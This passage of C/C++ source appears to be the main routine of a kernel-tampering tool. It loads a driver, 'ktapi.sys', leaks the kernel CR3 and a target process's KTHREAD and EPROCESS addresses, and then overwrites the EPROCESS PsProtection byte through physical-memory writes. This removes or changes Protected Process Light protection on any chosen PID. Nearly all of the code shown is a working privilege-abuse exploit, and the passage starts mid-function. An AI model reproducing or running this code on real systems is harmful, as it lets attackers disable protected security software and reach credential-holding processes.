    printf("[*] Target PID: %lu, Protection value: 0x%02X, offset: 0x%llx (build %lu)\n",
           (unsigned long)targetPid,
           (unsigned)protectionValue,
           (unsigned long long)protectionOffset,
           (unsigned long)build);

    if (protectionValue != 0x00)
    {
        printf("[*] Note: 0x00 removes PPL protection; non-zero sets a specific PS_PROTECTION value.\n");
    }

    char exeDir[MAX_PATH] = { 0 };
    if (!GetExeDirectory(exeDir, sizeof(exeDir)))
    {
        strncpy_s(exeDir, sizeof(exeDir), ".", _TRUNCATE);
    }

    // 1. Load ktapi.sys service unless --attach.
    if (!attachMode)
    {
        char sysPath[MAX_PATH];
        if (_snprintf_s(sysPath, sizeof(sysPath), _TRUNCATE,
                        "%s\\%s", exeDir, kDriverFileName) < 0)
        {
            printf("[-] Failed to build driver path\n");
            return 1;
        }

        printf("[*] Loading driver service with %s\n", sysPath);
        if (!StartKtapiService(sysPath))
        {
            CleanupKtapiService();
            return 1;
        }
    }
    else
    {
        printf("[*] Attach mode: assuming ktapi.sys is already loaded\n");
    }

    // 2. Open \\.\ktapi.
    KtapiDevice kt;
    if (!kt.Open())
    {
        printf("[-] Failed to open %s: error %lu\n", kDevicePath, GetLastError());
        if (!attachMode)
        {
            CleanupKtapiService();
        }
        return 1;
    }
    printf("[+] Opened %s\n", kDevicePath);

    bool success = false;

    // 3. Get ntoskrnl base using Eneio64PPL's GetNtosBase() method
    //    (EnumDeviceDrivers returns ntoskrnl.exe base first).
    const uint64_t ntBase = GetNtosBaseFromEnumDeviceDrivers();
    if (ntBase == 0)
    {
        printf("[-] Failed to get ntoskrnl base via EnumDeviceDrivers\n");
    }
    else
    {
        printf("[+] ntoskrnl base: 0x%llx\n", (unsigned long long)ntBase);

        // 4. Eneio64PPL-style CR3 discovery: scan Low Stub for HalpLMStub.
        uint64_t kernelCr3 = 0;
        uint64_t usedHalpOffset = 0;
        uint64_t halpStubPhysical = 0;

        if (!FindCr3ViaLowStub(kt, ntBase, &kernelCr3, &usedHalpOffset, &halpStubPhysical))
        {
            printf("[-] Could not find nt!HalpLMStub in Low Stub / CR3 not found\n");
        }
        else
        {
            printf("[+] Found Low Stub at physical 0x%llx (HalpLMStub offset 0x%llx)\n",
                   (unsigned long long)halpStubPhysical,
                   (unsigned long long)usedHalpOffset);
            printf("[+] Leaked CR3: 0x%llx\n", (unsigned long long)kernelCr3);

            // 5. Eneio64PPL-style KTHREAD leak via SystemHandleInformation.
            NtQuerySystemInformationFn querySystemInformation =
                (NtQuerySystemInformationFn)GetProcAddress(
                    GetModuleHandleA("ntdll.dll"),
                    "NtQuerySystemInformation");

            if (querySystemInformation == nullptr)
            {
                printf("[-] Failed to resolve NtQuerySystemInformation\n");
            }
            else
            {
                const uint64_t targetKthread =
                    LeakKthreadFromPid(querySystemInformation, targetPid);

                if (targetKthread == 0)
                {
                    printf("[-] Can't obtain target KTHREAD for PID %lu\n",
                           (unsigned long)targetPid);
                }
                else
                {
                    printf("[*] Target's KTHREAD virtual: 0x%llx\n",
                           (unsigned long long)targetKthread);

                    // 6. KTHREAD->Process pointer (EPROCESS virtual address).
                    const uint64_t processFieldVa = targetKthread + kEprocessOffsetFromKthread;
                    uint64_t processFieldPa = 0;

                    if (!kt.VirtToPhys(kernelCr3, processFieldVa, &processFieldPa))
                    {
                        printf("[-] VirtualToPhysical failed for KTHREAD->Process (0x%llx)\n",
                               (unsigned long long)processFieldVa);
                    }
                    else
                    {
                        uint64_t eprocessVirtual = 0;
                        if (!kt.ReadPhysU64(processFieldPa, &eprocessVirtual) ||
                            !IsKernelPointer(eprocessVirtual))
                        {
                            printf("[-] Failed to read EPROCESS pointer\n");
                        }
                        else
                        {
                            printf("[+] EPROCESS: 0x%llx\n",
                                   (unsigned long long)eprocessVirtual);

                            // 7. EPROCESS + PsProtection offset.
                            const uint64_t protectionVa = eprocessVirtual + protectionOffset;
                            uint64_t protectionPa = 0;

                            if (!kt.VirtToPhys(kernelCr3, protectionVa, &protectionPa))
                            {
                                printf("[-] VirtualToPhysical failed for PsProtection (0x%llx)\n",
                                       (unsigned long long)protectionVa);
                            }
                            else
                            {
                                unsigned char oldValue = 0xFF;
                                if (!kt.ReadPhys(protectionPa, &oldValue, sizeof(oldValue)))
                                {
                                    printf("[-] Failed to read old protection byte\n");
                                }
                                else
                                {
                                    printf("[*] PsProtection physical: 0x%llx, old value: 0x%02X\n",
                                           (unsigned long long)protectionPa,
                                           (unsigned)oldValue);

                                    if (!kt.WritePhys(protectionPa, &protectionValue, sizeof(protectionValue)))
                                    {
                                        printf("[-] Failed to write protection byte\n");
                                    }
                                    else
                                    {
                                        unsigned char verify = 0;
                                        if (kt.ReadPhys(protectionPa, &verify, sizeof(verify)) &&
                                            verify == protectionValue)
                                        {
                                            printf("[+] Protection changed: 0x%02X -> 0x%02X\n",
                                                   (unsigned)oldValue, (unsigned)verify);
                                            printf("[+] PPL protection update complete for PID %lu\n",
                                                   (unsigned long)targetPid);
                                            success = true;
                                        }
                                        else
                                        {
                                            printf("[-] Read-back verification failed\n");
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }
    // 7. Cleanup.
    kt.Close();
    if (!attachMode)
    {
        CleanupKtapiService();
    }

    printf("[*] Done\n");
    return success ? 0 : 1;
}